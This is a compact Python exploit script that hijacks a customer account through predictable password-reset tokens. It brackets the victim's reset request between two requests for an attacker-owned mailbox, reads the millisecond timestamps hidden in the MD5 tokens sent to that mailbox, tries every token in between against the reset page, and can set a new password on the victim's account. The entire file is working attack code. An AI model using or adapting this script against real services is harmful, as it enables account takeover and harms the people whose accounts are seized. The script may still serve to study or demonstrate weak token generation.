#!/usr/bin/python3 -I
# reset-sandwich.py <customer> <mode> [<new password>]: resets for Anna, the victim, Anna; the victim's millisecond is between.
import os, sys; sys.path.insert(0, os.path.dirname(os.path.realpath(__file__)))
from portal_reset import Mailbox, args, ask_reset, md5, opens, take_over
customer, mode, new = args("reset-sandwich.py <customer> <mode> [<new password>]", 1)
anna = Mailbox("anna.berg")
before, _, after = [ask_reset(u, mode) for u in ("anna.berg", customer, "anna.berg")]  # as fast as they go
ms = lambda second, token: next((m for m in range(second * 1000 - 1000, second * 1000 + 2000) if md5("anna.berg:%d" % m) == token), None)
newer, older = anna.new_tokens(mode, 2)          # her two links give their own milliseconds away
a, b = ms(before, older), ms(after, newer)
candidates = range(a + 1, b) if None not in (a, b) and b - a <= 300 else range(0)
print("%d candidates" % len(candidates) + (" (milliseconds %d to %d)" % (a + 1, b - 1) if candidates else ""))
for token in (md5("%s:%d" % (customer, m)) for m in candidates):
    if opens(mode, token): print("token %s…  → reset page" % token[:8]); sys.exit(new and print("new password %s: %s" % (new, take_over(mode, token, new))))
if candidates: print("no match")
